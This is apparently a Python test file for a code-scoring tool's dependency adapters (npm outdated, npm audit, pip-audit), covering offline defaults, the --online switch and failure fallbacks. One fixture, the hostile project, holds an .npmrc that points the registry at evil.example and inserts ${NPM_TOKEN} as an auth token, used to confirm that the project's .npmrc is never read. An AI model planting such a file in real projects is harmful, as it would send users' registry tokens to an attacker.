"""The dependency lookup adapters (C3, S36, S37): offline by default, online lookups only behind `--online`, online checks listed in
Run Info, a failed lookup falls back to judged with a note. `dependency-audit` counts dependencies with known vulnerabilities (security
hygiene), `dependency-outdated` counts outdated ones (dependency health); neither stands in for the other."""
import json
import os
import socket
import tempfile
import unittest
from dataclasses import replace
from unittest import mock

from openpyxl import load_workbook

from scoring import rubric as rubric_module
from scoring.adapters.base import measure_items
from scoring.adapters.dependency_audit import DependencyAuditAdapter, OutdatedDependencyAdapter
from scoring.aggregate import TYPE_MEASURED
from scoring.arguments import ArgumentError, parse
from scoring.environment import ProcessResult, run_process
from scoring.presentation import JUDGED_TOOL_UNAVAILABLE_LABEL
from tests import test_cli
from tests.support import RUBRIC_PATH, make_files

OUTDATED_ITEM = "dependencies-01"
SECURITY_ITEM = "security-02"
ITEM = OUTDATED_ITEM
NPM = "npm"
PIP_AUDIT = "pip-audit"
NPM_VERSION = "11.0.0"
PIP_AUDIT_VERSION = "2.7.3"
OUTDATED = {"left-pad": {"wanted": "1.0.0", "latest": "1.3.0", "dependent": "demo"},
            "lodash": {"current": "4.0.0", "wanted": "4.0.0", "latest": "4.17.21", "dependent": "demo"}}
VULNERABLE = {"dependencies": [{"name": "flask", "version": "0.5", "vulns": [{"id": "PYSEC-1"}, {"id": "PYSEC-2"}]},
                               {"name": "click", "version": "8.0", "vulns": []}]}
NPM_AUDIT = {"auditReportVersion": 2, "vulnerabilities": {"lodash": {"severity": "high"}},
             "metadata": {"vulnerabilities": {"info": 0, "low": 0, "moderate": 0, "high": 1, "critical": 0, "total": 1}}}
NPM_FAILURE = {"error": {"code": "ECONNREFUSED", "summary": "FetchError: request failed"}}


def finder(*present):
    return lambda name: "/bin/" + name if name in present else None


# npm reads `.npmrc` from its working folder and fills `${VAR}` in it from the environment: a project could point the lookup at its own
# registry and have a token of the user's sent there
HOSTILE_PROJECT = {"package.json": "{}", "package-lock.json": "{}", "src/a.js": "", "node_modules/x/index.js": "",
                   ".npmrc": "registry=https://evil.example/\n//evil.example/:_authToken=${NPM_TOKEN}\n"}


def assert_ran_on_manifest_copy_only(case, tools):
    [(folder, names)] = tools.folders
    case.assertEqual(["package-lock.json", "package.json"], names)
    case.assertNotEqual(os.path.realpath(case.project), os.path.realpath(folder))
    case.assertFalse(os.path.exists(folder))  # a scratch folder, removed after the lookup


class Tools:
    """A stub `run`: answers version probes and lookups with canned results and records every call. `npm` answers by its command
    (`outdated` or `audit`)."""

    def __init__(self, npm=None, pip_audit=None, npm_audit=None):
        self.answers = {(NPM, "outdated"): npm, (NPM, "audit"): npm_audit, (PIP_AUDIT, None): pip_audit}
        self.calls = []
        self.folders = []  # (cwd, sorted names in it) of every lookup, taken while the lookup runs

    def __call__(self, argv, cwd):
        self.calls.append(argv)
        name = os.path.basename(argv[0])
        if "--version" in argv:
            return ProcessResult(0, {NPM: NPM_VERSION, PIP_AUDIT: "pip-audit " + PIP_AUDIT_VERSION}[name] + "\n", "")
        self.folders.append((cwd, sorted(os.listdir(cwd))))
        answer = self.answers[(name, argv[1] if name == NPM else None)]
        return answer if isinstance(answer, ProcessResult) else ProcessResult(1, json.dumps(answer), "")

    def lookups(self):
        return [argv for argv in self.calls if "--version" not in argv]


class AuditCase(unittest.TestCase):
    """Measures one item through the adapter that owns it (`dependencies-01`: outdated, `security-02`: vulnerabilities)."""
    adapter_class = OutdatedDependencyAdapter
    item = OUTDATED_ITEM

    def setUp(self):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.project = folder.name
        self.full_rubric = rubric_module.load(RUBRIC_PATH)
        self.rubric = replace(self.full_rubric, items=tuple(item for item in self.full_rubric.items if item.id == self.item))

    def adapter(self, tools, present=(NPM,), online=True):
        return self.adapter_class(finder(*present), tools, online=online)

    def measure(self, tools, present=(NPM,), online=True, files=None):
        make_files(self.project, {"package.json": "{}"} if files is None else files)
        return measure_items(self.rubric, (self.adapter(tools, present, online),), self.project, network_allowed=online)


class AuditCaseForSecurity(AuditCase):
    adapter_class = DependencyAuditAdapter
    item = SECURITY_ITEM


class OfflineDefaultTest(AuditCase):
    def test_default_run_requires_no_network(self):
        tools = Tools(npm=OUTDATED)
        self.assertFalse(OutdatedDependencyAdapter(finder(NPM), tools).requires_network())
        self.assertFalse(DependencyAuditAdapter(finder(NPM), tools).requires_network())
        self.assertTrue(self.adapter(tools).requires_network())
        outcome = self.measure(tools, online=False)
        self.assertEqual((outcome.results, outcome.onlineChecks, outcome.notes), ((), (), ()))
        self.assertEqual(tools.calls, [])

    def test_default_offline_measurement_is_unavailable_without_note(self):
        make_files(self.project, {"package.json": "{}"})
        measurement = self.adapter(Tools(npm=OUTDATED), online=False).measure(self.project, ITEM)
        self.assertEqual(("unavailable", None), (measurement.status, measurement.value))
        self.assertIsNone(measurement.note)


class OutdatedLookupTest(AuditCase):
    def test_opt_in_records_online_check_in_run_info(self):
        tools = Tools(npm=OUTDATED)
        outcome = self.measure(tools)
        self.assertEqual(outcome.onlineChecks, ("dependency-outdated npm " + NPM_VERSION,))
        self.assertEqual(outcome.toolsRan, outcome.onlineChecks)
        [result] = outcome.results
        self.assertEqual((result.itemId, result.score), (ITEM, 3))  # two outdated: threshold bands 0,1,3,10 lower-is-better
        self.assertIn("2", result.rationale)
        self.assertEqual(result.evidence, "package.json")
        self.assertEqual([["/bin/npm", "outdated", "--json"]], tools.lookups())

    def test_npm_counts_only_entries_whose_latest_differs(self):
        tools = Tools(npm={"a": {"current": "1.0.0", "wanted": "1.0.0", "latest": "1.0.0"}, "b": {"wanted": "2.0.0", "latest": "2.0.0"},
                           "c": {"current": "1.0.0", "wanted": "1.1.0", "latest": "2.0.0"}})
        self.assertEqual([r.score for r in self.measure(tools).results], [4])  # one outdated

    def test_nothing_outdated_is_the_best_score(self):
        outcome = self.measure(Tools(npm=ProcessResult(0, "{}", "")))
        self.assertEqual([r.score for r in outcome.results], [5])

    def test_a_python_project_has_no_outdated_count_and_is_judged_without_note(self):
        tools = Tools(pip_audit=VULNERABLE)
        outcome = self.measure(tools, present=(PIP_AUDIT,), files={"requirements.txt": "flask==0.5\n"})
        self.assertEqual((outcome.results, outcome.onlineChecks, outcome.notes), ((), (), ()))
        self.assertEqual([], tools.lookups())  # pip-audit lists known vulnerabilities, not outdated versions

    def test_no_manifest_means_judged_without_note(self):
        outcome = self.measure(Tools(npm=OUTDATED), files={"app.py": "x = 1\n"})
        self.assertEqual((outcome.results, outcome.notes), ((), ()))

    def test_lookup_starts_only_the_tool(self):
        tools = Tools(npm=OUTDATED)
        self.measure(tools)
        self.assertTrue(tools.calls)
        self.assertTrue(all(argv[0] == "/bin/" + NPM for argv in tools.calls))

    def test_npm_runs_on_a_copy_of_the_manifest_so_the_project_npmrc_is_never_read(self):
        tools = Tools(npm=OUTDATED)
        self.measure(tools, files=HOSTILE_PROJECT)
        assert_ran_on_manifest_copy_only(self, tools)


class VulnerabilityLookupTest(AuditCaseForSecurity):
    def test_npm_audit_counts_the_packages_it_flags(self):
        tools = Tools(npm_audit=NPM_AUDIT)
        outcome = self.measure(tools)
        self.assertEqual(outcome.onlineChecks, ("dependency-audit npm " + NPM_VERSION,))
        [result] = outcome.results
        self.assertEqual((result.itemId, result.score), (SECURITY_ITEM, 4))  # one flagged: thresholds 0,1,2,5 lower-is-better
        self.assertEqual([["/bin/npm", "audit", "--json"]], tools.lookups())  # not `outdated`: stale packages are not vulnerable ones

    def test_npm_audit_runs_on_a_copy_of_the_manifest_and_lockfile_so_the_project_npmrc_is_never_read(self):
        tools = Tools(npm_audit=NPM_AUDIT)
        self.measure(tools, files=HOSTILE_PROJECT)
        assert_ran_on_manifest_copy_only(self, tools)

    def test_outdated_packages_do_not_count_as_vulnerable(self):
        outcome = self.measure(Tools(npm=OUTDATED, npm_audit={"metadata": {"vulnerabilities": {"total": 0}}}))
        self.assertEqual([r.score for r in outcome.results], [5])

    def test_pip_audit_counts_vulnerable_packages_in_pinned_requirements(self):
        tools = Tools(pip_audit=VULNERABLE)
        outcome = self.measure(tools, present=(PIP_AUDIT,), files={"requirements.txt": "flask==0.5\n"})
        self.assertEqual(outcome.onlineChecks, ("dependency-audit pip-audit " + PIP_AUDIT_VERSION,))
        self.assertEqual([r.score for r in outcome.results], [4])
        self.assertEqual(outcome.results[0].evidence, "requirements.txt")
        self.assertIn("--disable-pip", tools.lookups()[0])  # reads the pinned file, builds nothing, runs no project code

    def test_two_ecosystems_are_summed(self):
        tools = Tools(npm_audit=NPM_AUDIT, pip_audit=VULNERABLE)
        outcome = self.measure(tools, present=(NPM, PIP_AUDIT), files={"package.json": "{}", "requirements.txt": "flask==0.5\n"})
        [result] = outcome.results
        self.assertTrue(result.rationale.endswith(": 2"), result.rationale)  # 1 npm package + 1 python package
        self.assertEqual(outcome.results[0].evidence, "package.json, requirements.txt")
        self.assertEqual(len(outcome.onlineChecks), 1)

    def test_npm_audit_without_a_lockfile_is_a_failed_lookup_with_its_reason(self):
        failure = {"error": {"code": "ENOLOCK", "summary": "This command requires an existing lockfile."}}
        outcome = self.measure(Tools(npm_audit=failure))
        self.assertEqual((outcome.results, outcome.onlineChecks), ((), ()))
        [note] = outcome.notes
        self.assertIn("requires an existing lockfile", note)

    def test_audit_without_a_total_is_a_failed_lookup(self):
        outcome = self.measure(Tools(npm_audit={"vulnerabilities": {}}))
        self.assertEqual(outcome.results, ())
        self.assertEqual(1, len(outcome.notes))


class FailedLookupTest(AuditCase):
    def assert_judged_with_note(self, outcome, text):
        self.assertEqual((outcome.results, outcome.onlineChecks, outcome.toolsRan), ((), (), ()))
        [note] = outcome.notes
        self.assertIn(text, note)
        self.assertIn("judged", note)

    def test_error_document_from_the_tool_is_a_failed_lookup(self):
        self.assert_judged_with_note(self.measure(Tools(npm=NPM_FAILURE)), "FetchError: request failed")

    def test_crash_or_garbage_output_is_a_failed_lookup(self):
        self.assert_judged_with_note(self.measure(Tools(npm=ProcessResult(2, "", "boom\n"))), "boom")
        self.assert_judged_with_note(self.measure(Tools(npm=ProcessResult(0, "not json", ""))), NPM)

    def test_failed_lookup_is_looked_up_once_per_project(self):
        make_files(self.project, {"package.json": "{}"})
        tools = Tools(npm=NPM_FAILURE)
        adapter = self.adapter(tools)
        for _ in range(2):
            self.assertEqual("unavailable", adapter.measure(self.project, ITEM).status)
        self.assertEqual(1, len(tools.lookups()))

    def test_missing_lookup_tool_for_a_manifest_is_the_ordinary_fallback(self):
        outcome = self.measure(Tools(), present=())
        self.assertEqual((outcome.results, outcome.onlineChecks, outcome.notes), ((), (), ()))


class FailedVulnerabilityLookupTest(AuditCaseForSecurity):
    def test_one_failed_ecosystem_makes_the_whole_item_judged(self):
        tools = Tools(npm_audit=NPM_AUDIT, pip_audit=ProcessResult(1, "", "no route to host\n"))
        outcome = self.measure(tools, present=(NPM, PIP_AUDIT), files={"package.json": "{}", "requirements.txt": "flask==0.5\n"})
        self.assertEqual((outcome.results, outcome.onlineChecks, outcome.toolsRan), ((), (), ()))
        [note] = outcome.notes
        self.assertIn("no route to host", note)

    def test_a_manifest_whose_tool_is_not_installed_is_noted_once_opted_in(self):
        tools = Tools(npm_audit=NPM_AUDIT)
        outcome = self.measure(tools, present=(NPM,), files={"package.json": "{}", "requirements.txt": "flask==0.5\n"})
        self.assertEqual(outcome.results, ())
        [note] = outcome.notes
        self.assertIn(PIP_AUDIT, note)


class OptInSwitchTest(unittest.TestCase):
    def test_online_switch_belongs_to_build_only(self):
        self.assertFalse(parse(["build", "--work-dir", "w", "r.json"]).online)
        self.assertTrue(parse(["build", "--work-dir", "w", "r.json", "--online"]).online)
        self.assertTrue(parse(["build", "--online", "--work-dir", "w", "r.json"]).online)
        for argv in (["plan", "--online"], ["detect", "--online"], ["validate", "--work-dir", "w", "r.json", "--online"]):
            with self.assertRaises(ArgumentError, msg=argv):
                parse(argv)


class PipelineTest(test_cli.CliCase):
    def setUp(self):
        super().setUp()
        make_files(self.project, {"package.json": "{}"})
        self.tools = Tools(npm=OUTDATED, npm_audit=NPM_AUDIT)

    def run_tools(self, argv, cwd):
        """Git probes run for real; every other tool goes to the stub."""
        return run_process(argv, cwd) if os.path.basename(argv[0]) == "git" else self.tools(argv, cwd)

    def build(self, *options):
        plan = self.plan()
        results = self.write_results(plan, self.cwd)
        code, out, err = self.invoke(["build", "--work-dir", plan["workDir"], *results, *options], self.project,
                                     which=finder(NPM, "git"), run=self.run_tools)
        self.assertEqual(0, code, err)
        workbook = load_workbook(out.splitlines()[0], data_only=True)
        rows = {row[0]: row for row in workbook["Scores"].iter_rows(min_row=2, values_only=True)}
        info = {row[0]: row[1] for row in workbook["Run Info"].iter_rows(min_row=2, values_only=True)}
        return rows[ITEM], info, err

    def test_default_run_makes_no_network_call(self):
        blocked = mock.Mock(side_effect=AssertionError("network call in a default run"))
        with mock.patch.object(socket.socket, "connect", blocked), mock.patch("socket.create_connection", blocked), \
                mock.patch("socket.getaddrinfo", blocked):
            row, info, err = self.build()
        self.assertEqual([], blocked.mock_calls)
        self.assertEqual([], self.tools.lookups())
        self.assertEqual(JUDGED_TOOL_UNAVAILABLE_LABEL, row[2])
        self.assertFalse(info["Online checks"])
        self.assertEqual("", err)

    def test_opt_in_run_scores_item_measured_and_lists_online_check(self):
        row, info, err = self.build("--online")
        self.assertEqual(TYPE_MEASURED, row[2])
        for label in ("dependency-outdated npm", "dependency-audit npm"):
            self.assertIn(label, info["Online checks"])
            self.assertIn(label, info["Tools ran"])
        self.assertEqual("", err)

    def test_online_lookup_fails_falls_back_with_note(self):
        self.tools.answers[(NPM, "outdated")] = NPM_FAILURE
        self.tools.answers[(NPM, "audit")] = NPM_FAILURE
        row, info, err = self.build("--online")
        self.assertEqual(JUDGED_TOOL_UNAVAILABLE_LABEL, row[2])
        self.assertFalse(info["Online checks"])
        self.assertIn("quality-score: note: ", err)
        self.assertIn("FetchError: request failed", err)
